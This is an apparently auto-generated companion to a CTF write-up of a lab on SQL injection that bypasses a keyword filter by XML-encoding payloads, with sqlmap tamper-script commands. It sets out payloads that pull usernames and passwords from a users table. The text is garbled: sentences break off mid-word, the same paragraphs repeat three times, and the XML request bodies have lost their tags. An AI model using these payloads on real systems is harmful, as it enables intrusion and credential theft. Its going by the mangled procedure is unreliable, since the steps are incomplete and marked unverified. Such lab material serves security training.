# filter bypass via xml encoding

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1D48C2556B8DE69D`
> Repository: Crypto-Cat/CTF
> Original path: web/WebSecurityAcademy/sql_injection/filter_bypass_via_xml_encoding/writeup.md
> Source: https://github.com/Crypto-Cat/CTF/blob/5fcc2f5404842fee83b43fa2dae783722e75167f/web/WebSecurityAcademy/sql_injection/filter_bypass_via_xml_encoding/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** CTF
**Difficulty:** 

## Description

https://youtu.be/2iqMm0gMyHk "SQL injection with Filter Bypass via XML Encoding"

## Concept

https://youtu.be/2iqMm0gMyHk "SQL injection with Filter Bypass via XML Encoding"

## Objective

Reproduce the documented solution for filter bypass via xml encoding and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

burpsuite, sqlmap, file, cyberchef

## Phases

### analysis: Background

You can perform SQL injection attacks using any controllable input that is processed as a SQL query, e.g. some websites take input in JSON/XML format and use this to query the database. Different formats may even provide alternative ways for you to obfuscate attacks that are otherwise blocked due to WAFs and other defense mechanisms. Weak implementations often just look for common SQL injection keywords within the request and may be bypassed by simply encoding or escaping characters in the prohi

Documented artifact:

    
        123
    
    
        999 &#x53;ELECT * FROM information_schema.tables

### exploitation: Solution

Modify the POST request to include a ' and we get an error "Attack detected". Similarly, when we input a keyword like SELECT or UNION we get "Attack detected". When we try &#x53;ELECT there is no error. So we encode UNION SELECT username FROM users using the CyberChef encoder. Unfortunately, this returns 0 but if we move the payload to the . The request returns a list of users. Switch the parameter to password, e.g. UNION SELECT password FROM users. This is fine but good practice (imagine we hav

Documented artifact:

	1'
	1

**Expected:** carlos
administrator
382 units
wiener

### exploitation: Solution (command 2)

Modify the POST request to include a ' and we get an error "Attack detected". Similarly, when we input a keyword like SELECT or UNION we get "Attack detected". When we try &#x53;ELECT there is no error. So we encode UNION SELECT username FROM users using the CyberChef encoder. Unfortunately, this returns 0 but if we move the payload to the . The request returns a list of users. Switch the parameter to password, e.g. UNION SELECT password FROM users. This is fine but good practice (imagine we hav

Documented artifact:

	1 UNION
	1

**Expected:** carlos
administrator
382 units
wiener

### exploitation: Solution (command 3)

Modify the POST request to include a ' and we get an error "Attack detected". Similarly, when we input a keyword like SELECT or UNION we get "Attack detected". When we try &#x53;ELECT there is no error. So we encode UNION SELECT username FROM users using the CyberChef encoder. Unfortunately, this returns 0 but if we move the payload to the . The request returns a list of users. Switch the parameter to password, e.g. UNION SELECT password FROM users. This is fine but good practice (imagine we hav

Documented artifact:

	1 &#x53;ELECT
	1

**Expected:** carlos
administrator
382 units
wiener

### analysis: Bonus - SQLMap Tamper Scripts

Now for the SQLMap approach. First, list the -h and -hh then show how we can list the potential tamper scripts with sqlmap --list-tampers: Unfortunately, none of these worked - was expecting hexentities.py to work for sure. Increase verbosity to identify the issues. See the ouput "This lab is not accessible over HTTP" so we need HTTPS. Still not working, might be better to debug by proxying through burp. OK, so payload looks like. But we don't want the &amp; - checked -hh and found --skip-urlenc

```bash
sqlmap -r new.req --batch --tamper=hexentities -v 6
```

**Expected:** * decentities.py - HTML encode in decimal (using code points) all characters (e.g. ' -> &#39;)
* hexentities.py - HTML encode in hexadecimal (using code points) all characters (e.g. ' -> &#x31;)
* htmlencode.py - HTML encode (using code points) all non-alphanumeric characters (e.g. ' -> &#39;)
...
&amp;#x31;&amp;#x20;&amp;#x4f;&amp;#x52;&amp;#x44;&amp;#x45;&amp;#x52;&amp;#x20;&amp;#x42;&amp;#x59;&amp;#x20;&amp;#x39;&amp;#x37;&amp;#x32;&amp;#x32;&amp;#x2d;&amp;#x2d;&amp;#x20;&amp;#x49;&amp;#x76;&amp;#x53;&amp;#x42;
...
[PAYLOAD] &#x35;&#x36;&#x32;&#x30;
...
&amp;#x35;&amp;#x36;&amp;#x32;&amp;#x30;

### analysis: Bonus - SQLMap Tamper Scripts (command 2)

Now for the SQLMap approach. First, list the -h and -hh then show how we can list the potential tamper scripts with sqlmap --list-tampers: Unfortunately, none of these worked - was expecting hexentities.py to work for sure. Increase verbosity to identify the issues. See the ouput "This lab is not accessible over HTTP" so we need HTTPS. Still not working, might be better to debug by proxying through burp. OK, so payload looks like. But we don't want the &amp; - checked -hh and found --skip-urlenc

```bash
sqlmap -r new.req --batch --tamper=hexentities --force-ssl
```

**Expected:** * decentities.py - HTML encode in decimal (using code points) all characters (e.g. ' -> &#39;)
* hexentities.py - HTML encode in hexadecimal (using code points) all characters (e.g. ' -> &#x31;)
* htmlencode.py - HTML encode (using code points) all non-alphanumeric characters (e.g. ' -> &#39;)
...
&amp;#x31;&amp;#x20;&amp;#x4f;&amp;#x52;&amp;#x44;&amp;#x45;&amp;#x52;&amp;#x20;&amp;#x42;&amp;#x59;&amp;#x20;&amp;#x39;&amp;#x37;&amp;#x32;&amp;#x32;&amp;#x2d;&amp;#x2d;&amp;#x20;&amp;#x49;&amp;#x76;&amp;#x53;&amp;#x42;
...
[PAYLOAD] &#x35;&#x36;&#x32;&#x30;
...
&amp;#x35;&amp;#x36;&amp;#x32;&amp;#x30;

### analysis: Bonus - SQLMap Tamper Scripts (command 3)

Now for the SQLMap approach. First, list the -h and -hh then show how we can list the potential tamper scripts with sqlmap --list-tampers: Unfortunately, none of these worked - was expecting hexentities.py to work for sure. Increase verbosity to identify the issues. See the ouput "This lab is not accessible over HTTP" so we need HTTPS. Still not working, might be better to debug by proxying through burp. OK, so payload looks like. But we don't want the &amp; - checked -hh and found --skip-urlenc

```bash
sqlmap -r new.req --batch --tamper=hexentities --force-ssl --proxy=http://127.0.0.1:8080
```

**Expected:** * decentities.py - HTML encode in decimal (using code points) all characters (e.g. ' -> &#39;)
* hexentities.py - HTML encode in hexadecimal (using code points) all characters (e.g. ' -> &#x31;)
* htmlencode.py - HTML encode (using code points) all non-alphanumeric characters (e.g. ' -> &#39;)
...
&amp;#x31;&amp;#x20;&amp;#x4f;&amp;#x52;&amp;#x44;&amp;#x45;&amp;#x52;&amp;#x20;&amp;#x42;&amp;#x59;&amp;#x20;&amp;#x39;&amp;#x37;&amp;#x32;&amp;#x32;&amp;#x2d;&amp;#x2d;&amp;#x20;&amp;#x49;&amp;#x76;&amp;#x53;&amp;#x42;
...
[PAYLOAD] &#x35;&#x36;&#x32;&#x30;
...
&amp;#x35;&amp;#x36;&amp;#x32;&amp;#x30;

## Source

- Repository: `Crypto-Cat/CTF`
- Path: `web/WebSecurityAcademy/sql_injection/filter_bypass_via_xml_encoding/writeup.md`
- Commit: `5fcc2f5404842fee83b43fa2dae783722e75167f`
- URL: https://github.com/Crypto-Cat/CTF/blob/5fcc2f5404842fee83b43fa2dae783722e75167f/web/WebSecurityAcademy/sql_injection/filter_bypass_via_xml_encoding/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
